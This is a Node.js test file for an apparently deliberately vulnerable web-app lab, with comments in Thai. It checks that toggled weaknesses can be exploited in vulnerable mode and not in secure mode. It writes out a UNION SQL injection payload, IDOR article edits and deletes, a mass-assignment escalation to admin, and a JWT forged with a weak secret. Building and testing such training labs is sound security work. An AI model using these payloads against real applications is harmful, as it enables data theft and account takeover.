// ทดสอบว่าแต่ละ slot เปิด = เจาะได้, ปิด = เจาะไม่ได้ (ต้องมี Postgres ตาม DEV_DB_*)
const { test, before, after } = require("node:test");
const assert = require("node:assert");
const { spawn } = require("node:child_process");
const jwt = require("jsonwebtoken");

const FLAG = "FLAG{test-flag-123}";
const servers = [];

const start = async (port, config) => {
  const proc = spawn("node", ["index.js"], {
    cwd: __dirname + "/..",
    env: {
      ...process.env,
      PORT: String(port),
      LAB_CONFIG: config,
      LAB_FLAG: FLAG,
      JWT_KEY: "a-long-random-key-for-the-secure-variant-0123456789",
    },
    stdio: "ignore",
  });
  servers.push(proc);
  const base = `http://127.0.0.1:${port}`;
  for (let i = 0; i < 60; i++) {
    try {
      if ((await fetch(`${base}/api/tags`)).ok) return base;
    } catch {}
    await new Promise((r) => setTimeout(r, 500));
  }
  throw new Error("server ไม่ขึ้น");
};

const call = async (base, method, path, { token, body } = {}) => {
  const res = await fetch(base + path, {
    method,
    headers: {
      "content-type": "application/json",
      ...(token && { authorization: `Token ${token}` }),
    },
    body: body && JSON.stringify(body),
  });
  return { status: res.status, json: await res.json().catch(() => ({})) };
};

let n = 0;
const register = async (base) => {
  const name = `u${Date.now()}${n++}`;
  const r = await call(base, "POST", "/api/users", {
    body: { user: { username: name, email: `${name}@x.io`, password: "Passw0rd!" } },
  });
  assert.equal(r.status, 201);
  return r.json.user.token;
};

after(() => servers.forEach((s) => s.kill()));

const payload = "zzz%') UNION SELECT name, value, value, now() FROM \"Secrets\" --";

for (const [variant, exploitable] of [["sqli", true], ["secure", false]]) {
  test(`search = ${variant}`, async () => {
    const base = await start(3101 + (exploitable ? 0 : 1), `search=${variant}`);
    const r = await call(base, "GET", `/api/articles/search?q=${encodeURIComponent(payload)}`);
    const leaked = JSON.stringify(r.json).includes(FLAG);
    assert.equal(leaked, exploitable);
    const ok = await call(base, "GET", "/api/articles/search?q=express");
    assert.equal(ok.json.articles.length, 1);
  });
}

for (const [variant, exploitable] of [["idor", true], ["secure", false]]) {
  test(`article_access = ${variant}`, async () => {
    const base = await start(3103 + (exploitable ? 0 : 1), `article_access=${variant}`);
    const token = await register(base);
    const r = await call(base, "PUT", "/api/articles/q4-roadmap-draft", { token, body: { article: {} } });
    assert.equal(r.status === 200 && JSON.stringify(r.json).includes(FLAG), exploitable);
    const del = await call(base, "DELETE", "/api/articles/why-i-love-postgres", { token });
    assert.equal(del.status, exploitable ? 200 : 403);
  });
}

for (const [variant, exploitable] of [["mass_assignment", true], ["secure", false]]) {
  test(`profile_update = ${variant}`, async () => {
    const base = await start(3105 + (exploitable ? 0 : 1), `profile_update=${variant}`);
    const token = await register(base);
    await call(base, "PUT", "/api/user", { token, body: { user: { role: "admin", bio: "x" } } });
    const r = await call(base, "GET", "/api/admin/secret", { token });
    assert.equal(r.status === 200 && r.json.flag === FLAG, exploitable);
  });
}

for (const [variant, exploitable] of [["weak_secret", true], ["secure", false]]) {
  test(`jwt = ${variant}`, async () => {
    const base = await start(3107 + (exploitable ? 0 : 1), `jwt=${variant}`);
    const forged = jwt.sign({ username: "admin", email: "admin@conduit.lab" }, "secret");
    const r = await call(base, "GET", "/api/admin/secret", { token: forged });
    assert.equal(r.status === 200 && r.json.flag === FLAG, exploitable);
  });
}

test("baseline: login ไม่บอกว่าอีเมลมีอยู่จริงหรือไม่", async () => {
  const base = await start(3109, "");
  const a = await call(base, "POST", "/api/users/login", { body: { user: { email: "nobody@x.io", password: "x" } } });
  const b = await call(base, "POST", "/api/users/login", { body: { user: { email: "alice@conduit.lab", password: "x" } } });
  assert.equal(a.status, b.status);
  assert.deepEqual(a.json, b.json);
  const bad = await call(base, "GET", "/api/user", { token: "garbage" });
  assert.equal(bad.status, 401);
});
